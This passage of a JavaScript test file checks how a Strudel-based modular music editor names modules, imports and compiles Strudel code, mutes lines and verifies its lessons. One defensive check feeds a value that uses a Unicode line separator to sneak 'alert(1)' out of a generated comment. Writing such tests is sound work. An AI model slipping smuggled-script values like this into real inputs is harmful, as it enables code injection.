  check('Song parts: keeping the length takes the cycles from the next part, which keeps at least one', sum(P.songParts(kept, ar.id)) === '1:0+4 2:4+1 3:5+4' && P.movePartEnd(g, ar.id, 0, 99, { keepTotal: true })[0].value.slice(0, 2).join() === '4,1');
  check('Song parts: no change for the same place, a part keeps at least one cycle, and the last part sets the length', P.movePartEnd(g, ar.id, 0, 2).length === 0 && P.movePartEnd(g, ar.id, 0, -5)[0].value[0] === 1 && P.movePartEnd(g, ar.id, 2, 13, { keepTotal: true })[0].value[2] === 8);
  const np = mn('numpat', 0, 300, { text: '1@2 2@2 1!2@1 3' }); g.nodes.push(np); w(np, ar, 'order'); norm(g);
  const so = P.songParts(g, ar.id);
  check('Song parts: with a Number Pattern on "order" the parts follow it', sum(so) === '1:0+2 2:2+2 1:4+1 1:5+1 3:6+4' && so.orderId === np.id);
  const ord = JSON.parse(JSON.stringify(g)); P.applyParts(ord, P.movePartEnd(ord, ar.id, 1, 8)); norm(ord);
  const rep = P.movePartEnd(g, ar.id, 3, 10);
  check('Song parts: dragging rewrites the order pattern; a repeated token changes all its repeats', ord.nodes.find((n) => n.id === np.id).params.text === '1@2 2@6 1!2@1 3' && rep[0].value === '1@2 2@2 1@3!2 3' && await at(ord, 7) === 'e3' && await at(ord, 8) === 'c3');
  const fast = mn('fast', 700, 0); g.nodes.push(fast); g.wires = g.wires.filter((x) => x.from.node !== ar.id); w(ar, fast, 'in'); w(fast, o, 'in'); norm(g);
  check('Song parts: parts that a later module moves in time are not offered for dragging', !!P.songParts(g, ar.id).locked && P.songParts(g, ar.id).parts.length === 0 && P.movePartEnd(g, ar.id, 0, 5).length === 0);
}

// ---------- what a module plays: the words beside its name, in the song map and in the module search ----------
{
  const N = await import('../src/naming.js');
  const { MODULES: M } = await import('../src/modules.js');
  const node = (id, type, params = {}) => ({ id, type, x: 0, y: 0, params });
  const wire = (from, to, port = 'in') => ({ id: from + to + port, from: { node: from, port: 'out' }, to: { node: to, port } });
  const g = { v: 1, nodes: [node('s', 'sample', { name: 'bd hh sd:2*2 hh' }), node('m', 'melody', { root: 'C', scale: 'major', cells: [] }), node('a', 'synth', { wave: 'sawtooth' }), node('e', 'euclid', { pulses: 5, steps: 8 }), node('ev', 'every', { fn: 'rev', n: 4 }), node('r', 'reverb'), node('o', 'output')],
    wires: [wire('m', 'ev'), wire('ev', 'a'), wire('a', 'r'), wire('r', 'o'), wire('s', 'e'), wire('e', 'o')] };
  const of = (id) => N.summaryOf(g, g.nodes.find((n) => n.id === id));
  check('Names: sounds, a sequencer and a transform each say what they play', of('s') === 'kick · hat · snare' && of('a') === 'Sawtooth' && of('e') === '5 of 8' && of('ev') === 'reverse · first of 4' && of('m') === 'for Sawtooth' && of('r') === '', [of('s'), of('a'), of('e'), of('ev'), of('m')].join(' | '));
  const two = { ...g, nodes: [...g.nodes, node('b', 'synth', { wave: 'square' })], wires: [...g.wires, wire('m', 'b')] };
  check('Names: a sequencer that feeds two sounds names neither (it says its key)', N.summaryOf(two, two.nodes.find((n) => n.id === 'm')) === 'C major');
  const wiredG = { ...g, wires: [...g.wires, wire('a', 'e', 'p:pulses')] };
  check('Names: a setting that a cable drives is not stated', N.summaryOf(wiredG, wiredG.nodes.find((n) => n.id === 'e')) === '');
  check('Names: a song map lane is named after the sound at the start of its chain', N.voiceName(g, 'r') === 'Sawtooth' && N.voiceName(g, 'e') === 'kick · hat · snare');
  const degrees = { id: 'c', type: 'chords', x: 0, y: 0, params: { steps: 2, cells: [{ sym: 'C', d: { i: 4 } }, { sym: 'Am', d: { i: 1 } }] } };
  const keyed = { v: 1, nodes: [node('k', 'key', { root: 'D', scale: 'major' }), degrees], wires: [wire('k', 'c', 'key')] };
  check('Names: chords under a Key are named from the key, as they play', N.summaryOf(keyed, degrees) === 'A Em' && N.summaryOf({ v: 1, nodes: [degrees], wires: [] }, degrees) === 'C Am', N.summaryOf(keyed, degrees));
  const split = node('d', 'drums', { tracks: [{ name: 'bd', cells: [{ on: false, x: 'sub2', sub: [{ on: true }] }] }] });
  check('Names: a drum hit inside a split step counts', N.summaryOf({ v: 1, nodes: [split], wires: [] }, split) === 'kick', N.summaryOf({ v: 1, nodes: [split], wires: [] }, split));
  const swapped = (mid) => N.voiceName({ v: 1, nodes: [node('a', 'synth', { wave: 'sawtooth' }), mid], wires: [wire('a', mid.id)] }, mid.id);
  check('Names: a lane does not claim the Instrument sound when code or Harmonics can swap it', swapped(node('c', 'code', { code: '.s("square")' })) === 'Strudel Code (transform)' && swapped(node('h', 'harmonics', { base: 'user' })) === 'Harmonics' && swapped(node('h', 'harmonics', { base: 'keep' })) === 'Sawtooth');
  const { shortTitle } = await import('../src/formmap.js');
  check('Names: a cut lane name keeps its number', shortTitle('Electric guitar muted 2', 12) === 'Electric… 2' && shortTitle('Sawtooth', 12) === 'Sawtooth', shortTitle('Electric guitar muted 2', 12));
  check('Names: every module type gets a summary or none, without an error, on its default settings', Object.entries(M).every(([type, d]) => { const n = node('x', type, Object.fromEntries((d.params || []).map((p) => [p.key, p.def]))); try { return typeof N.summaryOf({ v: 1, nodes: [n], wires: [] }, n) === 'string'; } catch { return false; } }));
  check('Module search: a title match ranks above a description match, and nonsense matches nothing', N.moduleRank('echo', M.echo, 'echo') === 0 && N.moduleRank('off', M.off, 'echo') === 2 && N.moduleRank('notetext', M.notetext, 'out') === null && N.moduleRank('output', M.output, 'out') === 0 && N.moduleRank('echo', M.echo, 'zzzz') === null && N.STARTERS.every((t) => M[t]) && N.CODE_TYPES.every((t) => M[t]));
  // what Codex's test of level 2 found (handoff 0026)
  const one = (n) => N.summaryOf({ v: 1, nodes: [n], wires: [] }, n);
  check('Names: a sample name with a hyphen or a leading number is one sound', one(node('s', 'sample', { name: 'foo-bar' })).toLowerCase().includes('foo-bar') && one(node('s', 'sample', { name: '808bd ~ 808sd*2 hh:3' })).split(' · ').length === 3 && one(node('s', 'sample', { name: 'x'.repeat(200) })).length <= 24, one(node('s', 'sample', { name: '808bd ~ 808sd*2 hh:3' })));
  const held = node('m', 'melody', { steps: 4, root: 'C', scale: 'off', cells: [{ n: 'c3', len: 2 }, { n: 'e3' }, { n: null, x: 'sub2', sub: [{ n: 'g3' }] }, { n: null }] });
  check('Names: a melody preview leaves out covered notes and keeps split ones', one(held) === 'c3 g3', one(held));
  const chain = (...mids) => ({ v: 1, nodes: [...mids, node('o', 'output', { mvol: 1 })], wires: [...mids.slice(1).map((n, i) => wire(mids[i].id, n.id)), wire(mids.at(-1).id, 'o')] });
  const beat = () => node('s', 'sample', { name: 'bd', gain: 1 });
  const nothing = (gr) => N.nothingToHear(gr);
  check('Silence: an empty melody, rests, zero gain, a mask of zeros and a master volume of 0 are all nothing to hear', nothing(chain(node('m', 'melody', { steps: 4, scale: 'off', cells: [] }), node('a', 'synth', { gain: 1 }))) && nothing(chain(node('s', 'sample', { name: '~ ~' }))) && nothing(chain(node('s', 'sample', { name: 'bd', gain: 0 }))) && nothing(chain(beat(), node('k', 'mask', { pat: '0 0' }))) && nothing({ ...chain(beat()), nodes: [beat(), node('o', 'output', { mvol: 0 })] }));
  check('Silence: a sound that does play is never called silent', !nothing(chain(beat())) && !nothing(chain(held, node('a', 'synth', { gain: 1 }))) && !nothing(chain(beat(), node('k', 'mask', { pat: '1 0' }))) && !nothing(chain(node('r', 'reverb'))));
  const { viewFor, pitchModel } = await import('../src/modules.js');
  const holds = (to, pitch) => { const m = pitchModel(null, to.octave, to.nr), r = m.rank(pitch); return r >= m.rank(m.pitchAt(0)) && r <= m.rank(m.pitchAt(m.rows - 1)); };
  check('Melody view: "show" lands on a view that holds the note, and says when none can', holds(viewFor(null, 3, 7, 'c3'), 'c3') && holds(viewFor(null, 3, null, 'c5'), 'c5') && viewFor(null, 3, null, 'c7') === null, JSON.stringify([viewFor(null, 3, 7, 'c3'), viewFor(null, 3, null, 'c5')]));
}

// ---------- lastOf, firstOf and crackle density (D107) ----------
{
  const { importStrudel } = await import('../src/importer.js');
  const events = async (c) => (await evaluate(c, false)).queryArc(0, 16).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ${h.value.s} ${h.value.note ?? ''} ${h.value.speed ?? ''} ${h.value.density ?? ''}`).sort().join('|');
  // the shape of a song from the Breath of Strudel course, module 10: fills on the last cycle of a group
  const song = '$: s("bd*4").bank("RolandTR909")\n$: s("hh*8").bank("RolandTR909").lastOf(4, x => x.ply(2))\n$: s("bd sd").lastOf(8, x => x.fast(2))\n$: note("c2 c2 d#2 f2").s("sawtooth").firstOf(4, x => x.rev())\n$: s("crackle*4").density(0.2)';
  const r = importStrudel(song), { code } = compile(r.graph);
  check('Every N: a song with lastOf, firstOf and density imports with nothing skipped and no Code box', !r.error && r.report.skipped.length === 0 && !r.graph.nodes.some((n) => n.type === 'code') && r.graph.nodes.filter((n) => n.type === 'every').map((n) => n.params.when).join() === 'last,last,first', JSON.stringify(r.report.skipped) + code);
  check('Every N: that song plays the same events over 16 cycles', await events(code) === await events('stack(' + song.split('\n').map((l) => l.slice(3)).join(',') + ')'), code);
  check('Every N: a board saved before the choice existed still writes every()', compile({ v: 1, nodes: [{ id: 's', type: 'sample', params: { ...importStrudel('s("bd")').graph.nodes[0].params } }, { id: 'e', type: 'every', params: { n: 4, fn: 'rev' } }, { id: 'o', type: 'output', params: { ...r.graph.nodes.find((n) => n.type === 'output').params } }], wires: [{ id: 'a', from: { node: 's', port: 'out' }, to: { node: 'e', port: 'in' } }, { id: 'b', from: { node: 'e', port: 'out' }, to: { node: 'o', port: 'in' } }] }).code.includes('.every(4, rev)'));
  // .density is also a second name for fast() inside Strudel: it must stay the noise control, which adds no events
  check('Density: it changes the crackle, not the speed', (await evaluate('s("crackle*4").density(3)', false)).queryArc(0, 1).filter((h) => h.hasOnset()).length === 4);
  const kept = importStrudel('s("crackle*4").density("<0.01 0.04 0.2 0.5>".slow(2))');
  check('Density: a pattern of amounts is kept in a Code box and still passes the guard', kept.report.skipped.length === 0 && compile(kept.graph).code.includes('.density('), JSON.stringify(kept.report));
  check('Density: a plain synth does not write it', !compile(importStrudel('note("c3").s("sine")').graph).code.includes('density'));
}

// ---------- muted lines and hush() (D108) ----------
{
  const { importStrudel } = await import('../src/importer.js');
  const { applyCodeEdit } = await import('../src/reconcile.js');
  const events = async (c) => { const pat = await evaluate(c, false); return pat.queryArc(0, 4).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ${h.value.s} ${h.value.note ?? ''}`).sort().join('|'); };
  const song = '$: s("bd*4").duck("2")\n_$: note("c2*8").s("sawtooth").orbit(2)\n$: note("c4 e4").s("triangle").gain(0.3)\n_$: note("g2 a2").s("triangle").gain(0.2)\n$: s("hh*8").room(0.3)\nbass_: s("cp*2")';
  const r = importStrudel(song), out = compile(r.graph);
  check('Muting: a song with _$: and name_: lines imports with nothing skipped, and those sounds are muted', !r.error && r.report.skipped.length === 0 && r.graph.nodes.filter((n) => n.muted).length >= 3, JSON.stringify(r.report.skipped));
  check('Muting: it plays the same events as the original, and the kick still plays with its ducked sound muted', await events(out.code) === await events(song), out.code);
  const on = compile({ ...r.graph, nodes: r.graph.nodes.map((n) => ({ ...n, muted: false })) }).code;
  check('Muting: unmuting brings the muted lines back', (await events(on)).includes('sawtooth c2') && (await events(on)).includes(' cp '), on);
  const hushed = '$: s("bd*4")\n$: s("hh*8")\nhush()\n$: s("cp*2")';
  const h = importStrudel(hushed);
  check('hush(): the lines above it come in muted, the line below plays', h.report.skipped.length === 0 && h.graph.nodes.filter((n) => n.muted).length === 2 && await events(compile(h.graph).code) === await events(hushed), compile(h.graph).code);
  const g = importStrudel('$: s("bd*4")\n$: s("hh*8")').graph, base = compile(g).code;
  const typed = applyCodeEdit(g, base.replace('$: s("hh*8")', '_$: s("hh*8")'), { baseCode: base });
  check('Muting: typing _$: in the code panel mutes that module', typed.graph.nodes.filter((n) => n.muted).map((n) => n.params.name).join() === 'hh*8', JSON.stringify(typed.changes));
}

// ---------- changing values on dials, sustain, distortion level (D109) ----------
{
  const { importStrudel } = await import('../src/importer.js');
  const events = async (c) => (await evaluate(c, false)).queryArc(0, 8).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ` + Object.entries(h.value).map(([k, v]) => `${k}=${typeof v === 'number' ? +v.toFixed(4) : v}`).sort().join()).sort().join('|');
  const types = (r) => r.graph.nodes.map((n) => n.type);
  // the shape of a song from the Breath of Strudel course: accented hats, a swept filter, random panning, distortion with a level
  const song = '$: s("hh*8").bank("RolandTR909").gain(".5 .3 .8 .3").pan(rand).sustain(0).decay(0.05)\n$: s("bd*4").distort("2:.5")\n$: note("c2 c2 d#2 f2").s("sawtooth").lpf(sine.range(200, 4000).slow(8)).degradeBy(0.2)';
  const r = importStrudel(song), out = compile(r.graph);
  check('Dials: patterns and waves come in as Number Pattern and Wave modules, with no Code box', !r.error && r.report.skipped.length === 0 && types(r).includes('numpat') && types(r).includes('wave') && !types(r).includes('code') && !types(r).includes('codesource'), types(r).join() + JSON.stringify(r.report));
  check('Dials: that song plays the same events', await events(out.code) === await events('stack(' + song.split('\n').map((l) => l.slice(3)).join(',') + ')'), out.code);
  for (const c of ['s("hh*8").fast(2).gain(sine.range(0.2, 0.8))', 's("hh*8").swingBy(1/6, 4).pan(rand)', 's("hh*8").lastOf(4, x => x.ply(2)).gain(".5 .3")', 's("hh*8").roomsize(rand)']) {
    const k = importStrudel(c);
    check(`Dials: kept as code where a module would change the sound: ${c}`, !types(k).includes('wave') && !types(k).includes('numpat') && types(k).includes('code'), types(k).join());
  }
  for (const c of ['s("hh*8").sustain(0)', 's("bd*4").decay(0.2).sustain(0)', 's("bd*4").decay(0.2)', 's("hh*8").sustain(1)', 's("pad").attack(0.1).sus(0.5).release(0.2)']) check(`Source sustain: ${c} plays the same after import`, await events(compile(importStrudel(c).graph).code) === await events(c), compile(importStrudel(c).graph).code);
  check('Source sustain: on auto it is not written', !compile(importStrudel('s("bd").decay(0.2)').graph).code.includes('sustain'));
}

// ---------- Strudel dial names, cut, n, roomlp and roomdim, perlin (D110) ----------
{
  const { importStrudel } = await import('../src/importer.js'), { MODULES, paramName } = await import('../src/modules.js'), { noteToMidi } = await import('@strudel/core');
  const events = async (c) => (await evaluate(c, false)).queryArc(0, 8).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ` + Object.entries(h.value).map(([k, v]) => `${k}=${k === 'note' && typeof v === 'string' ? noteToMidi(v) : typeof v === 'number' ? +v.toFixed(4) : v}`).sort().join()).sort().join('|');
  const types = (r) => r.graph.nodes.map((n) => n.type);
  const wrong = [];
  for (const [t, d] of Object.entries(MODULES)) for (const q of d.params || []) if (q.call && !['s', 'bank'].includes(q.call) && !q.hide && !q.name && q.label !== q.call && !(t === 'fm' && q.key === 'attack')) wrong.push(`${t}.${q.key}: ${q.label} writes ${q.call}`);
  check('Dial names: a dial that writes a Strudel call is named with that call', wrong.length === 0, wrong.join('; '));
  const { plainName } = await import('../src/modules.js');
  const unnamed = [];
  for (const [t, d] of Object.entries(MODULES)) for (const q of d.params || []) if (q.kind === 'knob' && q.call && !q.hide && !['attack', 'decay', 'sustain', 'release', 'speed', 'density', 'detune', 'slider'].includes(paramName(q, {})) && !plainName(t, q, { type: 'lpf', sync: '', mode: '' })) unnamed.push(`${t}.${q.key}`);
  check('Dial names: every dial named with a Strudel word has a plain name to swap to', unnamed.length === 0, unnamed.join(' '));
  const f = MODULES.filter.params.find((q) => q.key === 'cutoff'), q = MODULES.filter.params.find((x) => x.key === 'q'), env = MODULES.filter.params.find((x) => x.key === 'fa');
  check('Dial names: the Filter dials follow its type', ['lpf', 'hpf', 'bpf'].every((type) => paramName(f, { type }) === type && paramName(q, { type }) === type.replace('f', 'q') && paramName(env, { type }) === type.slice(0, 2) + 'a'));
  for (const c of ['s("hh*4").n("0 1 2 3")', 's("bd*4").bank("RolandTR909").n("<0 1 2>")', 's("hh*8").n(2)', 's("[oh hh]*4").cut(1)', 's("bd*4, ~ cp").cut(1)',
    'note("c3").s("sawtooth").room(0.7).roomlp(3000).roomdim(4000)', 'note("c3 e3 g3 e3").s("sawtooth").lpf(perlin.range(300, 2000).slow(4))', 's("hh*8").pan(perlin)',
    'note("c2 <eb2 g2>".fast(2)).s("square")', 'note("[c3 eb3 g3]".sub(12)).s("sawtooth")']) {
    const r = importStrudel(c), out = compile(r.graph);
    check(`Gaps: ${c} comes in as modules with no Code box and plays the same`, !r.error && r.report.skipped.length === 0 && !types(r).includes('code') && !types(r).includes('codesource') && await events(out.code) === await events(c), out.code + ' ' + types(r).join() + JSON.stringify(r.report?.skipped));
  }
  for (const c of ['note("c3").s("sawtooth").roomlp(3000)', 's("hh*8").fast(2).n("0 1")']) check(`Gaps: kept as code: ${c}`, types(importStrudel(c)).includes('code'), types(importStrudel(c)).join());
  check('Gaps: on auto, n, cut and roomlp are not written', !/\.(n|cut|roomlp|roomdim)\(/.test(compile(importStrudel('s("bd").room(0.5)').graph).code));
}

// ---------- a Wave as the notes of a Note Pattern (D112) ----------
{
  const { importStrudel } = await import('../src/importer.js');
  const events = async (c) => (await evaluate(c, false)).queryArc(0, 16).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ${(+h.value.note).toFixed(4)} ${h.value.s}`).sort().join('|');
  for (const c of ['note(saw.range(40, 72).segment(32).slow(8)).s("sine")', 'note(sine.segment(8).range(48, 72)).s("triangle")', 'note(saw.range(40, 80).segment(64).slow(16)).s("square")', 'note(perlin.range(36, 60).slow(2).segment(6)).s("sawtooth").gain(0.5)']) {
    const r = importStrudel(c), out = compile(r.graph), types = r.graph.nodes.map((n) => n.type);
    check(`Wave as notes: ${c} becomes a Wave plugged into a Note Pattern and plays the same`, !r.error && r.report.skipped.length === 0 && types.includes('notetext') && types.includes('wave') && !types.includes('code') && !types.includes('codesource') && await events(out.code) === await events(c), out.code + ' ' + types.join() + JSON.stringify(r.report?.skipped));
    const again = importStrudel(out.code);
    check(`Wave as notes: the code it writes comes back the same: ${c}`, compile(again.graph).code === out.code, compile(again.graph).code);
  }
  const { noteToMidi } = await import('@strudel/core');
  const pitched = async (c) => (await evaluate(c, false)).queryArc(0, 8).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ${typeof h.value.note === 'string' ? noteToMidi(h.value.note) : h.value.note} ${h.value.s}`).sort().join('|');
  for (const c of ['n(sine.segment(16).range(0, 7)).scale("C4:minor").s("triangle")', 'n(perlin.segment(8).range(0, 12)).scale("C3:minor:pentatonic").s("sawtooth").lpf(2000)']) {
    const r = importStrudel(c), out = compile(r.graph), types = r.graph.nodes.map((n) => n.type);
    check(`Wave as scale steps: ${c} becomes a Wave plugged into a Note Pattern and plays the same`, !r.error && r.report.skipped.length === 0 && types.includes('wave') && !types.includes('code') && !types.includes('codesource') && await pitched(out.code) === await pitched(c) && compile(importStrudel(out.code).graph).code === out.code, out.code + ' ' + types.join() + JSON.stringify(r.report?.skipped));
  }
  const bare = importStrudel('note(saw.range(40, 72)).s("sine")');
  check('Wave as notes: a wave with no segment stays as code', !bare.graph.nodes.some((n) => n.type === 'notetext'));
}

// ---------- what else can be plugged into a Note Pattern's notes (D112, found by the module audit) ----------
{
  const eg = () => ({ v: 1, nodes: [], wires: [] }), { makeNode } = await import('../src/graph.js');
  const chain = (specs) => { const g = eg(); const n = specs.map(([ty, p]) => makeNode(ty, 0, 0, p || {})); g.nodes.push(...n); n.slice(0, -1).forEach((a, i) => g.wires.push({ id: 'w' + i, from: { node: a.id, port: 'out' }, to: { node: n[i + 1].id, port: i === 0 ? 'p:text' : 'in' } })); return compile(g); };
  const count = async (c) => (await evaluate(c, false)).queryArc(0, 2).filter((h) => h.hasOnset()).length;
  const glide = chain([['random', { rate: 'glide', min: 48, max: 72 }], ['notetext'], ['synth'], ['output']]);
  check('Note cable: a gliding Random is read segment times a cycle, so it plays notes', /\.segment\(8\)/.test(glide.code) && await count(glide.code) === 16, glide.code);
  const macro = chain([['macro', { value: 0.5, mode: 'sweep' }], ['notetext'], ['synth'], ['output']]);
  check('Note cable: a Macro sweeps two octaves of notes, not the whole keyboard', /range\(48, 72\)/.test(macro.code), macro.code);
  const filtered = chain([['wave', { shape: 'saw', min: 48, max: 72 }], ['notetext'], ['notefilter', { pcs: [true] }], ['synth'], ['output']]);
  check('Note cable: a Note filter says it cannot read cabled notes instead of filtering the hidden text', filtered.issues.some((i) => /Note filter: the notes come from a cable/.test(i.msg)), JSON.stringify(filtered.issues.map((i) => i.msg)));
}

// ---------- the envelope and delay dials hold what is heard (D114) ----------
{
  const { makeNode } = await import('../src/graph.js'), { cleanParams } = await import('../src/validate.js'), { importStrudel: imp } = await import('../src/importer.js');
  const { heardEnv } = await import('../src/modules.js');
  const build = (specs) => { const g = { v: 1, nodes: specs.map(([ty, p]) => makeNode(ty, 0, 0, p || {})), wires: [] }; g.nodes.slice(0, -1).forEach((a, i) => g.wires.push({ id: 'w' + i, from: { node: a.id, port: 'out' }, to: { node: g.nodes[i + 1].id, port: 'in' } })); return g; };
  const heardOf = async (code, wave) => { const v = (await evaluate(code, false)).queryArc(0, 1).filter((h) => h.hasOnset())[0].value; return heardEnv(Object.fromEntries(['attack', 'decay', 'sustain', 'release'].filter((k) => v[k] !== undefined).map((k) => [k, v[k]])), wave); };
  const turned = build([['melody'], ['synth'], ['output']]); turned.nodes[1].params.decay = 0.5;   // one dial turned by hand
  const tc = compile(turned).code, th = await heardOf(tc, 'sawtooth');
  check('Envelope: turning one Instrument dial leaves the other three sounding as they read', th.decay === 0.5 && th.sustain === 0.6 && th.attack === 0.001 && th.release === 0.01, tc);
  const pasted = imp('$: note("c3 e3").s("sawtooth").decay(0.5)'), ps = pasted.graph.nodes.find((n) => n.type === 'synth').params, pc = compile(pasted.graph).code;
  check('Envelope: pasted .decay() alone shows sustain near 0 (as it sounds) and is written back as it was', ps.sustain === 0.001 && ps.decay === 0.5 && /\.decay\(0\.5\)/.test(pc) && !/\.sustain\(/.test(pc), pc);
  const piano = makeNode('synth', 0, 0, { wave: 'piano' });
  check('Envelope: a recorded sound left alone shows full sustain and writes no envelope', piano.params.sustain === 1 && !/\.(attack|decay|sustain|release)\(/.test(compile(build([['melody'], ['synth', { wave: 'piano' }], ['output']])).code));
  const old = cleanParams('synth', { wave: 'sawtooth', attack: 0.001, decay: 0.5, sustain: 0.6, release: 0.01 });
  check('Envelope: a board saved before keeps its sound, and its dials move to it', old.sustain === 0.001 && old.decay === 0.5 && cleanParams('synth', old).sustain === 0.001 && cleanParams('synth', { ...old, sustain: 0.6 }).sustain === 0.6);
  const fresh = compile(build([['sample'], ['delay'], ['output']])).code;
  check('Delay: a new Delay writes the time its dial shows', /\.delaytime\(0\.25\)/.test(fresh), fresh);
  const bare = imp('$: s("bd").delay(0.5)'), bc = compile(bare.graph).code;
  check('Delay: pasted .delay() without a time shows auto and writes no delaytime', bare.graph.nodes.find((n) => n.type === 'delay').params.time < 0 && !/delaytime/.test(bc), bc);
  check('Delay: a saved Delay left on 0.25 s (which was never written) becomes auto; a chosen time stays', cleanParams('delay', { time: 0.25 }).time < 0 && cleanParams('delay', { time: 0.4 }).time === 0.4 && cleanParams('delay', { time: 0.25, heard: 1 }).time === 0.25);
}

// ---------- named sample sounds (D116) ----------
{
  const { SAMPLE_INFO } = await import('../src/sampleinfo.js'), c = await import('../src/catalog.js'), { soundGlyph, hasSoundIcon } = await import('../src/soundicons.js');
  const names = Object.keys(SAMPLE_INFO);
  check('Sound names: every named sample has a filter the picker knows and a drawing that exists', names.length > 100 && names.every((n) => c.SAMPLE_CATS.includes(c.sampleCategoryOf(n)) && hasSoundIcon(soundGlyph(n, c.sampleCategoryOf(n)))) && c.SAMPLE_CATS.every(hasSoundIcon));
  check('Sound names: birds, spoken numbers and the 808 kick are found where a person would look', c.describe('birds:3') === 'Birds' && c.sampleCategoryOf('birds') === 'Animals' && c.sampleCategoryOf('numbers') === 'Voice' && c.sampleCategoryOf('808bd') === 'Drums' && c.describe('bd') === 'Bass drum (kick)' && c.sampleCategoryOf('dork2') === 'Other');
}

{
  const { INSTRUMENTS, categoryOf } = await import('../src/instruments.js'), { soundGlyph, hasSoundIcon } = await import('../src/soundicons.js');
  const art = (id) => soundGlyph(id, categoryOf(id)), odd = INSTRUMENTS.filter((i) => (i.id || i[0]).startsWith('gm_') && art(i.id || i[0]) === 'Other');
  check('Instrument drawings: no General MIDI sound is left on the plain "Other" drawing, and each drawing exists', !odd.length && INSTRUMENTS.every((i) => hasSoundIcon(art(i.id || i[0]))) && art('gm_telephone') === 'phone' && art('gm_shakuhachi') === 'Winds', JSON.stringify(odd.map((i) => i.id || i[0])));
}

{
  const { instrumentOf } = await import('../src/instruments.js'), c = await import('../src/catalog.js'), { importStrudel } = await import('../src/importer.js');
  const r = importStrudel('$: note("c3*4").s("crackle").density(0.2)'), made = r.graph.nodes.find((n) => n.type === 'synth'), code = compile(r.graph).code;
  check('Noise: white, pink, brown and crackle are in both sound pickers as made sounds, and crackle plays on an Instrument with its density', ['white', 'pink', 'brown', 'crackle'].every((id) => instrumentOf(id)?.cat === 'Noise' && c.sampleItems('').find((i) => i.id === id)?.kind === 'synth') && made?.params.wave === 'crackle' && code.includes('.density(0.2)'), code);
}

{
  const { importStrudel } = await import('../src/importer.js'), { guardCode } = await import('../src/guard.js');
  const read = (code) => { const r = importStrudel(code), made = r.graph.nodes.find((n) => n.type === 'synth'); return { r, made, out: compile(r.graph).code }; };
  const a = read('$: note("c3 e3").s("sawtooth").noise(0.3)'), b = read('$: note("c3").s("sine").noise(sine.range(0, 0.5).slow(4))'), c = read('$: note("c3").s("supersaw").noise(0.3)');
  check('Noise dial: .noise() on a plain wave comes in as the Instrument dial, is written back and passes the guard', a.made?.params.noise === 0.3 && a.out.includes('.noise(0.3)') && !a.r.graph.nodes.some((n) => n.type === 'code') && !guardCode(a.out), a.out);
  check('Noise dial: a moving amount keeps moving, and a sound that ignores noise is left as written', b.out.includes('.noise(') && b.out.includes('sine') && !guardCode(b.out) && c.out.includes('noise(0.3)') && !c.made?.params.noise, b.out + ' | ' + c.out);
}

{
  const { importStrudel } = await import('../src/importer.js'), { guardCode } = await import('../src/guard.js');
  const read = (code) => { const r = importStrudel(code); return { r, f: r.graph.nodes.filter((n) => n.type === 'filter').map((n) => n.params), out: compile(r.graph).code }; };
  const hp = read('$: note("c3").s("sawtooth").hpf(500).hpenv(4).hpa(0.02).hpd(0.3).hps(0)'), bp = read('$: note("c3").s("sawtooth").bpf(900).bpenv(2).bpa(0.1).bpd(0.2).bps(0.5)');
  check('Filter envelopes: high-pass and band-pass envelopes come in whole, are written back and pass the guard (the guard refused them before, so the board was silent)', !hp.r.report.skipped.length && !bp.r.report.skipped.length && ['.hpf(500)', '.hpenv(4)', '.hpa(0.02)', '.hpd(0.3)', '.hps(0)'].every((x) => hp.out.includes(x)) && ['.bpf(900)', '.bpenv(2)', '.bps(0.5)'].every((x) => bp.out.includes(x)) && !guardCode(hp.out) && !guardCode(bp.out), hp.out + bp.out);
  const lp = read('$: note("c3").s("sawtooth").lpf(300).lpenv(4)'), both = read('$: note("c3").s("sawtooth").lpf(300).hpf(200).hpenv(2).bpf(900)'), alone = read('$: note("c3").s("sawtooth").hpenv(2)');
  check('Filter envelopes: lpf keeps its cutoff next to lpenv, a line keeps each of its filters, and an envelope with no filter adds none', lp.out.match(/\.lpf\(/g)?.length === 1 && lp.out.includes('.lpf(300)') && ['.lpf(300)', '.hpf(200)', '.hpenv(2)', '.bpf(900)'].every((x) => both.out.includes(x)) && !alone.f.length && alone.out.includes('.hpenv(2)') && !alone.out.includes('.hpf('), [lp.out, both.out, alone.out].join(' | '));
}

{
  const { importStrudel, skippedAsComments } = await import('../src/importer.js'), { checkSync } = await import('../src/textsync.js');
  const r = importStrudel('$: note("c3").s("sawtooth").midi()\n$: note("e3").s("sine")\nfoo(1,\n  2)\n'), note = skippedAsComments(r.report.skipped), text = compile(r.graph).code.replace(/\n*$/, '\n\n') + note;
  check('Skipped lines: what an import leaves out is written as comment lines under the code, which still agrees with the board', r.report.skipped.length > 0 && note.includes('.midi()') && note.includes('//   ') && note.trim().split('\n').every((l) => l.startsWith('//')) && checkSync(r.graph, text).state === 'ok' && skippedAsComments([]) === '' && skippedAsComments([{ line: 1, reason: 'x', text: 'a\u2028alert(1)' }]).trim().split(/[\n\u2028]/).every((l) => l.startsWith('//')), text + JSON.stringify(checkSync(r.graph, text)));
}

{
  const { guardCode } = await import('../src/guard.js');
  const bad = [];
  for (const l of LESSONS) {
    if (!l.goal) bad.push(l.id + ': no goal');
    if (l.id === 'feature-test') continue;
    if (!l.try || !l.show) { bad.push(l.id + ': no try'); continue; }
    const g = l.graph(), was = compile(g), muted = g.nodes.filter((n) => n.muted).length;
    if (!l.show(g)) { bad.push(l.id + ': Show me found nothing'); continue; }
    const now = compile(g);
    if (now.code === was.code && g.nodes.filter((n) => n.muted).length === muted) bad.push(l.id + ': Show me changes nothing');
    const extra = now.issues.filter((i) => !was.issues.some((w) => w.msg === i.msg));
    if (extra.length) bad.push(l.id + ': ' + extra[0].msg);
    if (guardCode(now.code) && !guardCode(was.code)) bad.push(l.id + ': ' + guardCode(now.code));
    try { if (!(await evaluate(now.run ?? now.code, false)).queryArc(0, 8).some((h) => h.hasOnset())) bad.push(l.id + ': silent after'); } catch (e) { bad.push(l.id + ': ' + e.message); }
    if (l.show({ nodes: [], wires: [] })) bad.push(l.id + ': Show me claims success on an empty board');
  }
  check(`learning path: every lesson has a goal, and Show me changes its board, which still plays (${LESSONS.length} lessons)`, !bad.length, bad.join(' | '));
